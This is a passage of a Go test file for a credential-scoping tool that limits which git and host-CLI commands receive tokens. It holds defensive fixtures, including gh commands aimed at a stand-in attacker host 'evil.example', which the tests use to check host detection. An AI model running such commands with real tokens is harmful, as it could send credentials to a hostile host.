		{"ghe.example.test", "ghe.example.test", "sh", false},
		{"github.com", "", "extension upgrade x", false},
		{"github.com", "", "skill update --all", false},
		{"github.com", "", "su", false},
		{"github.com", "", "skill install acme/proj --upstream", false},
		{"github.com", "", "skill install acme/proj", true},
		{"github.com", "", "api user", true},
		{"acme.ghe.com", "acme.ghe.com", "skills update", false},
		{"github.com", "", "skill publish --dry-run", false},
		{"acme.ghe.com", "acme.ghe.com", "skill publish", false},
		{"ghe.example.test", "ghe.example.test", "skill publish", true},
	} {
		t.Setenv("GH_HOST", c.ghHost)
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = c.cred, strings.Fields(c.args)
		a.ghMayHold(c.cred)
		if a.acct.ghToken != c.token || (a.acct.ghStateHost == "") != c.token {
			t.Errorf("%s: gh %s: token %v, reason %q, want token %v", c.cred, c.args, a.acct.ghToken, a.acct.ghStateHost, c.token)
		}
	}
}

// gh 2.96's extension install with --force upgrades an installed extension of the same name, whoever the repo's owner, and the upgrade asks the host in that extension's manifest. So it gets no token, as extension upgrade doesn't (2026120915011280).
func TestGhStateHostInstallForce(t *testing.T) { // [dgdhq]
	for _, args := range []string{"extension install o/gh-x --force", "ext install --force other/gh-x", "extensions install o/gh-x --force=true"} {
		for _, ghToken := range []bool{false, true} {
			if got := ghStateHost(strings.Fields(args), ghToken, func() bool { return false }); got == "" {
				t.Errorf("gh %s (GH_TOKEN %v): no reason, so gh holds the token", args, ghToken)
			}
		}
	}
	logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && printf '%s\n' 'eif: extension install --force'`)
	t.Setenv("GH_PROMPT_DISABLED", "1")
	for _, c := range []struct{ cred, ghHost, args string }{
		{"ghe.example.test", "ghe.example.test", "extension install acme/gh-x --force"},
		{"ghe.example.test", "ghe.example.test", "eif acme/gh-x"},
		{"github.com", "", "ext install o/gh-x --force"},
	} {
		t.Setenv("GH_HOST", c.ghHost)
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = c.cred, strings.Fields(c.args)
		a.ghMayHold(c.cred)
		if a.acct.ghToken || a.acct.ghStateHost == "" {
			t.Errorf("%s: gh %s: token %v, reason %q, want no token", c.cred, c.args, a.acct.ghToken, a.acct.ghStateHost)
		}
	}
}

// gh hands an extension its whole environment, and the extension may run gh auth status or anything else gitsby can't read, so a command that runs one gets no token, and raw gh says which (2026121009154056).
func TestGhExtensionGetsNoToken(t *testing.T) { // [dgp4h]
	logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && printf '%s\n' 'xa: x status' "xs: '!gh x'" 'ls: pr list'`)
	t.Setenv("GH_PROMPT_DISABLED", "1")
	for _, c := range []struct {
		cred, ghHost, args, ext string
	}{
		{"ghe.example.test", "ghe.example.test", "x", "x"},
		{"ghe.example.test", "ghe.example.test", "x auth status", "x"},
		{"ghe.example.test", "ghe.example.test", "--help x", "x"},
		{"ghe.example.test", "ghe.example.test", "extension exec x", "x"},
		{"ghe.example.test", "ghe.example.test", "ext exec x --flag", "x"},
		{"ghe.example.test", "ghe.example.test", "xa", "x"},
		{"ghe.example.test", "ghe.example.test", "xs", "x"},
		{"github.com", "", "dash", "dash"},
		{"github.com", "", "extensions exec dash", "dash"},
	} {
		t.Setenv("GH_HOST", c.ghHost)
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = c.cred, strings.Fields(c.args)
		a.ghMayHold(c.cred)
		if a.acct.ghToken || !strings.Contains(a.acct.ghStateHost, "gh extension "+c.ext+" ") {
			t.Errorf("%s: gh %s: token %v, reason %q, want no token and the extension %s named", c.cred, c.args, a.acct.ghToken, a.acct.ghStateHost, c.ext)
		}
	}
	// gh's own commands, and aliases for them, keep it.
	for _, args := range []string{"pr list", "ls", "extension list", "ext install o/gh-x", "help", "--version", ""} {
		t.Setenv("GH_HOST", "ghe.example.test")
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = "ghe.example.test", strings.Fields(args)
		a.ghMayHold("ghe.example.test")
		if !a.acct.ghToken {
			t.Errorf("gh %s: no token, reason %q", args, a.acct.ghStateHost)
		}
	}
}

// gh copilot runs the Copilot CLI with gh's whole environment, as gh runs an extension, so it gets no token either, by name or through an alias, and raw gh says why (2026121520333402).
func TestGhCopilotGetsNoToken(t *testing.T) { // [dgq0e]
	logCalls(t, "gh", `[ "$1 $2" = "alias list" ] && printf '%s\n' 'cp: copilot -- -p' "cps: '!gh copilot \"\$@\"'"`)
	t.Setenv("GH_PROMPT_DISABLED", "1")
	for _, c := range []struct{ cred, ghHost, args string }{
		{"ghe.example.test", "ghe.example.test", "copilot"},
		{"ghe.example.test", "ghe.example.test", "copilot -- -p hi"},
		{"ghe.example.test", "ghe.example.test", "--help copilot"},
		{"ghe.example.test", "ghe.example.test", "cp hi"},
		{"ghe.example.test", "ghe.example.test", "cps -p hi"},
		{"github.com", "", "copilot -p hi"},
		{"acme.ghe.com", "acme.ghe.com", "copilot -- -p hi"},
		{"acme.ghe.com", "acme.ghe.com", "cp hi"},
	} {
		t.Setenv("GH_HOST", c.ghHost)
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = c.cred, strings.Fields(c.args)
		a.ghMayHold(c.cred)
		if a.acct.ghToken || !strings.Contains(a.acct.ghStateHost, "Copilot CLI") {
			t.Errorf("%s: gh %s: token %v, reason %q, want no token and the Copilot CLI named", c.cred, c.args, a.acct.ghToken, a.acct.ghStateHost)
		}
	}
	// copilot as a word gh takes as an argument is no command, so it keeps the token.
	for _, args := range []string{"help copilot", "pr view copilot", "search repos copilot"} {
		t.Setenv("GH_HOST", "ghe.example.test")
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.ghArgs = "ghe.example.test", strings.Fields(args)
		a.ghMayHold("ghe.example.test")
		if !a.acct.ghToken {
			t.Errorf("gh %s: no token, reason %q", args, a.acct.ghStateHost)
		}
	}
}

// The helper account apply writes checks the host in sh, since git runs it without
// us. It has to agree with sameService on every host as git hands it over.
func TestFragmentHelperHostCheck(t *testing.T) { // [dfh5x]
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	fakeTool(t, "git", `case "$*" in
"config --global --includes --get gitsby.host") echo "$FAKE_TOKEN_HOST" ;;
"config --global --includes --get gitsby.ghTokenFile") echo "$FAKE_TOKEN_FILE" ;;
esac`)
	file := filepath.ToSlash(filepath.Join(t.TempDir(), "tok"))
	if err := os.WriteFile(file, []byte("tok_helper\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("FAKE_TOKEN_FILE", file)
	helper := strings.TrimPrefix(fragmentHelper(false), "!")
	for _, c := range []struct{ asked, tokenHost string }{
		{"gitea.example.test", "gitea.example.test"},
		{"Gitea.Example.TEST", "gitea.example.test"},
		{"github.com", "gitea.example.test"},
		{"gitea.example.test", "github.com"},
		{"git.example.test:3000", "git.example.test:3000"},
		{"git.example.test:3000", "git.example.test"},
		{"gitea.example.test:443", "gitea.example.test"},
		{"Gitea.Example.Test:443", "gitea.example.test"},
		{"gitea.example.test:", "gitea.example.test"},
		{"gitea.example.test:8443", "gitea.example.test"},
		{"git.example.test", ""},
		{"", "git.example.test"},
	} {
		t.Setenv("FAKE_TOKEN_HOST", c.tokenHost)
		cmd := exec.Command(sh, "-c", helper+` "$@"`, "helper", "get")
		cmd.Stdin = strings.NewReader("protocol=https\nhost=" + c.asked + "\n\n")
		out, err := cmd.Output()
		if err != nil {
			t.Fatalf("%q: %v", c.asked, err)
		}
		gave, want := strings.Contains(string(out), "password=tok_helper"), sameService(c.asked, c.tokenHost)
		if gave != want {
			t.Errorf("asked for %q with gitsby.host %q: gave a token %v, sameService says %v", c.asked, c.tokenHost, gave, want)
		}
	}
}

func TestServiceHost(t *testing.T) { // [de9k6]
	for in, want := range map[string]string{
		"ssh.gitlab.gnome.org": "gitlab.gnome.org",
		"ssh.github.com":       "github.com",
		"gitlab.gnome.org":     "gitlab.gnome.org",
		"ssh.local":            "ssh.local",
		"ssh":                  "ssh",
		"":                     "",
	} {
		if got := serviceHost(in); got != want {
			t.Errorf("%q -> %q, want %q", in, got, want)
		}
	}
}

// glab finds the repo only through a remote on GITLAB_HOST, so a remote on the
// account host's ssh name gets that name there, and the API keeps the account host.
func TestGlabRemoteHost(t *testing.T) { // [dea3n]
	for _, c := range []struct{ remote, host, wantHost, wantAPI string }{
		{"ssh.gitlab.example.test", "gitlab.example.test", "https://ssh.gitlab.example.test", "gitlab.example.test"},
		{"gitlab.example.test", "gitlab.example.test", "", ""},
		{"GitLab.example.test", "gitlab.example.test", "", ""},
		{"ssh.other.test", "gitlab.example.test", "", ""},
		{"", "gitlab.example.test", "", ""},
	} {
		testGrant(t, c.host, "tok_gl")
		a := newApp(newPrinter())
		a.acct.credHost = c.host
		a.git.originRef.set(remoteRef{host: c.remote, owner: "grp", name: "proj"})
		a.glabRemoteHost()
		if got, api := grantVar("glab", "GITLAB_HOST"), grantVar("glab", "GITLAB_API_HOST"); got != c.wantHost || api != c.wantAPI {
			t.Errorf("%q: GITLAB_HOST=%q GITLAB_API_HOST=%q, want %q %q", c.remote, got, api, c.wantHost, c.wantAPI)
		}
	}
}

func TestIsGitLabHost(t *testing.T) { // [dea1b]
	t.Setenv("GITLAB_HOST", "https://code.example.test/")
	for host, want := range map[string]bool{
		"gitlab.com":           true,
		"gitlab.gnome.org":     true,
		"ssh.gitlab.gnome.org": true,
		"GitLab.example.test":  true,
		"code.example.test":    true,
		"github.com":           false,
		"git.example.test":     false,
		"mygitlab.test":        false,
		"":                     false,
	} {
		if got := isGitLabHost(host); got != want {
			t.Errorf("%q: got %v, want %v", host, got, want)
		}
	}
}

// glab's JSON is read by hand, so key order, spacing, escapes and nesting are
// all the reader's to get right. A nested "state" is the author's, not the MR's.
func TestReadGlabMR(t *testing.T) { // [df04m]
	for _, c := range []struct {
		in   string
		list bool
		ok   bool
		want glabMR
	}{
		{`{"iid":7,"state":"opened","source_branch":"feat"}`, false, true, glabMR{"7", "opened", "feat", "", "", ""}},
		{"\n {\n\t\"source_branch\" : \"feat\" ,\r\n \"state\":\"merged\", \"iid\" : 12 }\n", false, true, glabMR{"12", "merged", "feat", "", "", ""}},
		{`{"author":{"state":"active","id":3},"labels":["a","b"],"state":"opened","source_branch":"feat"}`, false, true, glabMR{"", "opened", "feat", "", "", ""}},
		{`{"title":"a \"quoted\", title}","source_branch":"x\"y,z","state":"opened"}`, false, true, glabMR{"", "opened", `x"y,z`, "", "", ""}},
		{`{"source_branch":"café\/\\ 😀","state":"opened"}`, false, true, glabMR{"", "opened", "café/\\ \U0001F600", "", "", ""}},
		{`{"draft":false,"merged_at":null,"x":-1.5e3,"state":"closed","source_branch":"b"}`, false, true, glabMR{"", "closed", "b", "", "", ""}},
		{`[{"iid":3,"source_branch":"a"},{"iid":4}]`, true, true, glabMR{"3", "", "a", "", "", ""}},
		{`{"source_branch":"hotfix/x","author":{"target_branch":"no"},"target_branch":"dev","state":"opened"}`, false, true, glabMR{"", "opened", "hotfix/x", "dev", "", ""}},
		{`{"target_branch":null}`, false, false, glabMR{}},
		{`[]`, true, false, glabMR{}},
		{` [ ] `, true, false, glabMR{}},
		{`{}`, false, true, glabMR{}},
		{``, false, false, glabMR{}},
		{`[{"iid":3}]`, false, false, glabMR{}},
		{`{"iid":3}`, true, false, glabMR{}},
		{`{"iid":3,}`, false, false, glabMR{}},
		{`{"iid":3}x`, false, false, glabMR{}},
		{`{"iid":"3"}`, false, false, glabMR{}},
		{`{"iid":3.5}`, false, false, glabMR{}},
		{`{"state":null}`, false, false, glabMR{}},
		{`{"x":tru,"state":"opened"}`, false, false, glabMR{}},
		{`{"x":[1,],"state":"opened"}`, false, false, glabMR{}},
		{`{"source_branch":"a` + "\n" + `b"}`, false, false, glabMR{}},
		{`{"source_branch":"a\qb"}`, false, false, glabMR{}},
		{`{"source_branch":"a\u00"}`, false, false, glabMR{}},
		{`{"source_branch":"a`, false, false, glabMR{}},
		{`{"x":` + strings.Repeat("[", 2000) + strings.Repeat("]", 2000) + `}`, false, false, glabMR{}},
		{`{"iid":9,"source_project_id":41,"target_project_id":7,"author":{"source_project_id":7},"source_branch":"main","target_branch":"dev"}`, false, true, glabMR{"9", "", "main", "dev", "41", "7"}},
		{`{"source_project_id":7,"target_project_id":7}`, false, true, glabMR{"", "", "", "", "7", "7"}},
		{`{"source_project_id":"41"}`, false, false, glabMR{}},
		{`{"source_project_id":-4}`, false, false, glabMR{}},
		{`{"target_project_id":null}`, false, false, glabMR{}},
		{`[{"iid":3,"source_project_id":41,"target_project_id":7},{"iid":4,"source_project_id":7,"target_project_id":7}]`, true, true, glabMR{"4", "", "", "", "7", "7"}},
		{`[{"iid":3,"source_project_id":41,"target_project_id":7}]`, true, false, glabMR{}},
	} {
		got, ok := readGlabMR(c.in, c.list)
		if ok != c.ok || got != c.want {
			t.Errorf("readGlabMR(%q, %v) = %+v, %v; want %+v, %v", c.in, c.list, got, ok, c.want, c.ok)
		}
	}
}

// A Fix that names an account key spells it the way 'account set' and the file take it. tokenFile came back in 3 notes after the key went lower case. The second form is pasteLine's, which these lines go through since 2026120313540462.
func TestFixKeysAreSetFields(t *testing.T) { // [df366]
	keyRE := regexp.MustCompile(`account set "\s*\+[^+]+\+\s*" (\w+)|account set", [^,()]+(?:\)\s*\+\s*" |, ")(\w+)`)
	seen := 0
	for _, f := range binarySources(t) {
		body, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		for _, m := range keyRE.FindAllStringSubmatch(string(body), -1) {
			seen++
			key := m[1] + m[2]
			if !slices.Contains(accountSetFields, key) {
				t.Errorf("%s: 'account set <name> %s' isn't a key 'account set' takes", f, key)
			}
		}
	}
	if seen == 0 {
		t.Fatal("no 'account set <name> <key>' literal found; the pattern no longer matches the source")
	}
}

// One grant per run: each host CLI gets its own variable in its own environment,
// the tools that run git get the helper's, and nothing goes into the process's own.
// gh's variable in git's environment went on to any Enterprise host through the
// helper 'gh auth setup-git' writes (2026112017135870).
func TestGrantGoesOnlyToItsTool(t *testing.T) { // [dfjxb]
	testGrant(t, "ghe.example.test", "tok_grant")
	grantFor("gh", "GH_ENTERPRISE_TOKEN=tok_grant")
	grantFor("glab", "GITLAB_TOKEN=tok_grant")
	grantFor("tea", "GITEA_TOKEN=tok_grant")
	own := map[string]string{"gh": "GH_ENTERPRISE_TOKEN", "glab": "GITLAB_TOKEN", "tea": "GITEA_TOKEN"}
	for _, tool := range []string{"git", "tig", "lazygit", "gh", "glab", "tea", "tea-cli", "/usr/bin/git", `C:\Git\cmd\GIT.EXE`, "ssh", "sh", "tput"} {
		key := toolKey(tool)
		for _, v := range []string{"GH_TOKEN", "GH_ENTERPRISE_TOKEN", "GITLAB_TOKEN", "GITEA_TOKEN", hostTokenVar} {
			want := own[key] == v || (v == hostTokenVar && gitRunners[key])
			if got := grantVar(tool, v) == "tok_grant"; got != want {
				t.Errorf("%s gets %s: %v, want %v", tool, v, got, want)
			}
		}
	}
	for _, kv := range os.Environ() {
		if strings.Contains(kv, "tok_grant") {
			t.Errorf("the grant is in the process's own environment: %s", kv)
		}
	}
}

// The spawn sites, run: git gets the helper's variable and none of gh's or glab's,
// also under remoteEnv, and gh gets its own.
func TestGrantReachesChildren(t *testing.T) { // [dfjxc]
	show := `echo "ghe=${GH_ENTERPRISE_TOKEN:-} gl=${GITLAB_TOKEN:-} host=${GITSBY_GRANT_TOKEN:-}"`
	fakeTool(t, "git", show)
	fakeTool(t, "gh", show)
	testGrant(t, "ghe.example.test", "tok_grant")
	grantFor("gh", "GH_ENTERPRISE_TOKEN=tok_grant")
	grantFor("glab", "GITLAB_TOKEN=tok_grant")
	if got := runOut("git"); got != "ghe= gl= host=tok_grant" {
		t.Errorf("git got %q", got)
	}
	cmd := toolCmd("git")
	cmd.Env = newApp(newPrinter()).remoteEnv()
	if out, _ := cmd.Output(); strings.TrimSpace(string(out)) != "ghe= gl= host=tok_grant" {
		t.Errorf("git under remoteEnv got %q", out)
	}
	if got := runOut("gh"); got != "ghe=tok_grant gl= host=tok_grant" {
		t.Errorf("gh got %q", got)
	}
	if got := probeGhLogin(context.Background(), toolEnv("gh")); got != "ghe=tok_grant gl= host=tok_grant" {
		t.Errorf("the gh login probe got %q", got)
	}
}

// credFill runs real git credential fill for host in env, with any -c pairs first, and returns the password line or nothing.
func credFill(t *testing.T, env []string, host string, cfg ...string) string {
	t.Helper()
	return credFillAs(t, env, "https", host, cfg...)
}

// credFillAs is credFill for a remote on protocol, as git asks for an http:// one.
func credFillAs(t *testing.T, env []string, protocol, host string, cfg ...string) string {
	t.Helper()
	var args []string
	for _, c := range cfg {
		args = append(args, "-c", c)
	}
	cmd := toolCmd("git", append(args, "credential", "fill")...)
	cmd.Env = append(env, "GIT_TERMINAL_PROMPT=0", "GIT_ASKPASS=", "SSH_ASKPASS=")
	cmd.Stdin = strings.NewReader("protocol=" + protocol + "\nhost=" + host + "\n\n")
	out, err := cmd.Output()
	// No helper answering is a plain exit 128. A git that never started would read as that and pass every "gets nothing" case.
	var exit *exec.ExitError
	if err != nil && !errors.As(err, &exit) {
		t.Fatalf("git credential fill didn't run: %v", err)
	}
	for _, line := range strings.Split(string(out), "\n") {
		if strings.HasPrefix(line, "password=") {
			return strings.TrimSpace(line)
		}
	}
	return ""
}

// credFixture sets up what a run with a grant for ghe.example.test leaves: a helper for another host in the global config and one in the caller's GIT_CONFIG_*, then gitsby's own pair, numbered on.
func credFixture(t *testing.T) {
	t.Helper()
	if _, err := toolPath("git"); err != nil {
		t.Skip("no git")
	}
	global := filepath.Join(t.TempDir(), "global")
	if err := os.WriteFile(global, []byte("[credential \"https://other.example.test\"]\n\thelper = \"!f(){ echo username=u; echo password=tok_global; }; f\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv("GIT_CONFIG_GLOBAL", global)
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	for k, v := range map[string]string{
		"GIT_CONFIG_KEY_0": helperKey("caller.example.test"), "GIT_CONFIG_VALUE_0": "!f(){ echo username=u; echo password=tok_caller; }; f",
		"GIT_CONFIG_KEY_1": helperKey("ghe.example.test"), "GIT_CONFIG_VALUE_1": "",
		"GIT_CONFIG_KEY_2": helperKey("ghe.example.test"), "GIT_CONFIG_VALUE_2": grantHelper,
		"GIT_CONFIG_COUNT": "3", userEnvVar: "acct",
	} {
		t.Setenv(k, v)
	}
	testGrant(t, "ghe.example.test", "tok_grant")
}

// A git that gh, glab or tea starts gets no helper but gitsby's, since gh's and glab's helpers answer any host with the tool's own variable, which that git keeps (2026120313535843). gh's own -c helper is read after the clear, so it still answers for its host. Any other git keeps every helper.
func TestHostCLIGitGetsOnlyOurHelper(t *testing.T) { // [dg4zs]
	credFixture(t)
	ghOwn := []string{helperKey("ghe.example.test") + "=", helperKey("ghe.example.test") + "=!f(){ echo username=u; echo password=tok_ghown; }; f"}
	for _, tool := range []string{"gh", "glab", "tea", "tea-cli"} {
		env := toolEnv(tool)
		for _, host := range []string{"other.example.test", "caller.example.test", "OTHER.example.test"} {
			if got := credFill(t, env, host); got != "" {
				t.Errorf("a git %s starts, asked for %s: %s", tool, host, got)
			}
		}
		if got := credFill(t, env, "ghe.example.test"); got != "password=tok_grant" {
			t.Errorf("a git %s starts, asked for the grant's host: %q, want gitsby's helper", tool, got)
		}
		if got := credFill(t, env, "ghe.example.test", ghOwn...); got != "password=tok_ghown" {
			t.Errorf("a git %s starts with its own -c helper: %q, want that helper's", tool, got)
		}
	}
	for _, tool := range []string{"git", "tig", "lazygit"} {
		env := toolEnv(tool)
		if got := credFill(t, env, "other.example.test"); got != "password=tok_global" {
			t.Errorf("%s asked for another host: %q, want the global helper's", tool, got)
		}
		if got := credFill(t, env, "caller.example.test"); got != "password=tok_caller" {
			t.Errorf("%s asked for the caller's host: %q, want the caller's helper", tool, got)
		}
		if got := credFill(t, env, "ghe.example.test"); got != "password=tok_grant" {
			t.Errorf("%s asked for the grant's host: %q", tool, got)
		}
	}
}

// envValue is the last value env gives key, as exec reads a repeated key.
func envValue(env []string, key string) string {
	value := ""
	for _, kv := range env {
		if k, v, _ := strings.Cut(kv, "="); k == key {
			value = v
		}
	}
	return value
}

// gh gets GH_PATH naming gitsby only for its commands that start a git with gh's helper, and only while the run holds a grant. Elsewhere gh runs GH_PATH as gh itself: auth setup-git writes it into the git config, and extensions and codespace run it (2026120317325583).
func TestGhPathOnlyForGitCommands(t *testing.T) { // [dg6n6]
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", "")
	testGhGrant(t, "ghe.example.test", "tok_grant")
	takes := [][]string{
		{"repo", "sync"}, {"repo", "clone", "o/r", "--", "--recurse-submodules"}, {"repo", "fork", "--clone"}, {"repo", "create", "x", "--source", ".", "--push"}, {"repo", "new"},
		{"pr", "checkout", "1"}, {"pr", "co", "1"}, {"pr", "create"}, {"pr", "new"}, {"pr", "merge", "1"}, {"pr", "-R", "o/r", "checkout", "1"}, {"pr", "--repo=o/r", "checkout", "1"},
		{"issue", "develop", "1", "--checkout"}, {"gist", "clone", "abc"}, {"extension", "install", "o/gh-x"}, {"ext", "upgrade", "--all"}, {"extensions", "upgrade", "x"}, {"skill", "publish"}, {"skills", "publish"},
	}
	for _, args := range takes {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != self {
			t.Errorf("gh %v: GH_PATH %q, want %q", args, got, self)
		}
	}
	leaves := [][]string{
		nil, {"auth", "setup-git"}, {"auth", "login"}, {"auth", "git-credential", "get"}, {"api", "user"}, {"repo", "view"}, {"pr", "list"}, {"co", "1"}, {"x", "repo", "sync"},
		{"extension", "exec", "x"}, {"codespace", "ssh"}, {"skill", "install", "o/r"}, {"repo", "--", "sync"}, {"-R", "repo", "sync"},
	}
	for _, args := range leaves {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != "" {
			t.Errorf("gh %v: GH_PATH %q, want none", args, got)
		}
	}
	for _, tool := range []string{"git", "glab", "tea"} {
		if got := envValue(toolEnv(tool, "repo", "clone", "o/r"), "GH_PATH"); got != "" {
			t.Errorf("%s repo clone: GH_PATH %q, want none", tool, got)
		}
	}
	// Every spawn but the handover goes through named, which reads the command's own args.
	if got := envValue(toolCmd("gh", "repo", "sync").Env, "GH_PATH"); got != self {
		t.Errorf("toolCmd gh repo sync: GH_PATH %q, want %q", got, self)
	}
	setGrant("", "")
	if got := envValue(toolEnv("gh", "repo", "sync"), "GH_PATH"); got != "" {
		t.Errorf("with no grant, gh repo sync: GH_PATH %q, want none, so gh's own helper answers as under plain gh", got)
	}
}

// gh finds its command words as cobra 1.10's Find does: a flag with no '=' before them takes the next word as its value unless it's a bool of that level, and a flag cobra doesn't know takes one too. So 'pr -b xx checkout' is pr checkout, and gitsby reads it the same, for GH_PATH, for an alias, and for the hosts gh is pointed at (2026120718074386).
func TestGhCommandPastFlagValues(t *testing.T) { // [dgayq]
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", "")
	testGhGrant(t, "ghe.example.test", "tok_grant")
	grantGhAliases(parseGhAliases(ghAliasList))
	takes := [][]string{
		{"pr", "-b", "xx", "checkout", "1"}, {"pr", "--branch", "xx", "checkout", "1"}, {"repo", "--branch", "main", "sync"}, {"--zz", "x", "pr", "checkout"}, {"pr", "--zz=1", "checkout"}, {"pr", "-bxx", "checkout", "1"},
		{"", "pr", "checkout", "1"}, {"pr", "", "checkout"}, {"-b", "xx", "co", "1"}, {"pr", "-b", "xx", "c", "1"}, {"-R", "o/r", "pr", "-b", "xx", "checkout"},
	}
	for _, args := range takes {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != self {
			t.Errorf("gh %q: GH_PATH %q, want %q", args, got, self)
		}
	}
	leaves := [][]string{{"--version", "pr", "checkout", "1"}, {"pr", "--version", "checkout"}, {"pr", "-b", "checkout"}, {"pr", "--branch", "checkout", "1"}, {"-b", "pr", "checkout"}, {"pr", "-b", "xx", "list"}, {"-b", "co", "1"}}
	for _, args := range leaves {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != "" {
			t.Errorf("gh %q: GH_PATH %q, want none", args, got)
		}
	}
	if !ghMayBeAlias([]string{"-b", "xx", "co", "1"}) {
		t.Error("gh -b xx co 1: not read as an alias")
	}
	for in, want := range map[string]string{
		"-u up repo clone evil.example/a/b":        "evil.example",
		"issue -R a/b transfer 1 evil.example/c/d": "evil.example",
		"--zz x issue transfer 1 evil.example/c/d": "evil.example",
		"--version repo clone evil.example/a/b":    "evil.example",
		"pr -b repo list":                          "",
	} {
		if got := strings.Join(ghNamedHosts(strings.Fields(in)), " "); got != want {
			t.Errorf("ghNamedHosts %q -> %q, want %q", in, got, want)
		}
	}
	if got := strings.Join(ghNamedHosts([]string{"", "repo", "clone", "evil.example/a/b"}), " "); got != "evil.example" {
		t.Errorf("ghNamedHosts with an empty word first -> %q, want evil.example", got)
	}
}

// gh gets GH_PATH only while it holds the grant's token. Pointed at another host, or under a Gitea or GitLab account, gh acts as its own login, so its own helper answers as under plain gh, where gitsby's would answer only the grant's host and give the clone or push nothing (2026120718074366).
func TestGhPathOnlyWhileGhHoldsTheToken(t *testing.T) { // [dgayr]
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", "")
	for _, grant := range []func(){
		func() { testGrant(t, "ghe.example.test", "tok_grant") },
		func() { testGrant(t, "gitea.example.test", "tok_gt"); grantFor("tea", "GITEA_TOKEN=tok_gt") },
		func() { testGrant(t, "github.com", "tok_gh"); grantFor("gh", "GH_TOKEN=tok_other") },
	} {
		grant()
		for _, args := range [][]string{{"repo", "sync"}, {"repo", "clone", "https://other.example.test/a/b"}, {"repo", "create", "a/b", "--push"}, {"pr", "checkout", "1"}} {
			if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != "" {
				t.Errorf("gh %q with gh holding no grant: GH_PATH %q, want none", args, got)
			}
		}
	}
	testGrant(t, "github.com", "tok_gh")
	grantFor("gh", "GH_TOKEN=tok_gh")
	if got := envValue(toolEnv("gh", "repo", "sync"), "GH_PATH"); got != self {
		t.Errorf("gh repo sync with gh holding the grant: GH_PATH %q, want %q", got, self)
	}
}

// ghAliasList is what 'gh alias list' printed on gh 2.96 for these aliases, with more added in the forms yaml.v3 writes.
const ghAliasList = `c2: co
co: pr checkout
colon: 'pr list --search "a: b"'
cr: repo clone "o/r" -- --recurse-submodules
hash: 'pr list --search #x'
loop: loop2
loop2: loop
ml: |-
    !echo a
    echo b
need: pr $1 $2
p: pr $1
pr: repo sync
pr c: pr checkout
q: issue list --label "bug fix" --search 'a b'
quoted: "pr\tcheckout"
run x: pr checkout
sh1: '!echo hi $1'
'@sq': repo sync
`

// An alias for one of gh's commands that start a git with gh's helper, such as gh's default 'co' for 'pr checkout', gets GH_PATH as the command does. A shell alias doesn't, since what it starts may run GH_PATH as gh, nor one gh would refuse (2026120419332699).
func TestGhPathThroughAliases(t *testing.T) { // [dg7gj]
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("GH_PATH", "")
	testGhGrant(t, "ghe.example.test", "tok_grant")
	if got := envValue(toolEnv("gh", "co", "1"), "GH_PATH"); got != "" {
		t.Fatalf("gh co 1 with no aliases read: GH_PATH %q, want none", got)
	}
	grantGhAliases(parseGhAliases(ghAliasList))
	takes := [][]string{{"co", "1"}, {"co"}, {"c2", "1"}, {"-R", "o/r", "co", "1"}, {"pr", "c", "1"}, {"pr", "-R", "o/r", "c", "1"}, {"p", "checkout", "1"}, {"p", "co"}, {"cr"}, {"@sq"}, {"quoted"}, {"run", "x"}}
	for _, args := range takes {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != self {
			t.Errorf("gh %q: GH_PATH %q, want %q", args, got, self)
		}
	}
	leaves := [][]string{{"sh1", "x"}, {"ml"}, {"q"}, {"colon"}, {"hash"}, {"loop"}, {"need", "checkout"}, {"p", "list"}, {"pr", "list"}, {"pr", "co2"}, {"run", "ls"}, {"none", "1"}, {"auth", "setup-git"}, {"--", "co"}}
	for _, args := range leaves {
		if got := envValue(toolEnv("gh", args...), "GH_PATH"); got != "" {
			t.Errorf("gh %q: GH_PATH %q, want none", args, got)
		}
	}
	if got := envValue(toolCmd("gh", "co", "1").Env, "GH_PATH"); got != self {
		t.Errorf("toolCmd gh co 1: GH_PATH %q, want %q", got, self)
	}
	setGrant("", "")
	if got := envValue(toolEnv("gh", "co", "1"), "GH_PATH"); got != "" {
		t.Errorf("a new grant kept the old run's aliases: GH_PATH %q", got)
	}
}

// parseGhAliases reads each form yaml.v3 writes a string in, and ghSplitWords splits as gh's shlex does.
func TestParseGhAliases(t *testing.T) { // [dg7gk]
	got := parseGhAliases(ghAliasList + "  indented: x\n# comment\nnocolon\n'open: x\n")
	want := map[string]string{
		"c2": "co", "co": "pr checkout", "colon": `pr list --search "a: b"`, "cr": `repo clone "o/r" -- --recurse-submodules`, "hash": "pr list --search #x",
		"loop": "loop2", "loop2": "loop", "ml": "!", "need": "pr $1 $2", "p": "pr $1", "pr": "repo sync", "pr c": "pr checkout",
		"q": `issue list --label "bug fix" --search 'a b'`, "quoted": "pr\tcheckout", "run x": "pr checkout", "sh1": "!echo hi $1", "@sq": "repo sync",
	}
	if !maps.Equal(got, want) {
		t.Errorf("parseGhAliases:\n got %q\nwant %q", got, want)
	}
	splits := map[string][]string{
		`issue list --label "bug fix" --search 'a b'`: {"issue", "list", "--label", "bug fix", "--search", "a b"},
		`a\ b "c\"d" 'e\f' x#y`:                       {"a b", `c"d`, `e\f`, "x#y"},
		"a #c d\nb\t\"\"":                             {"a", "b", ""},
		"":                                            nil,
	}
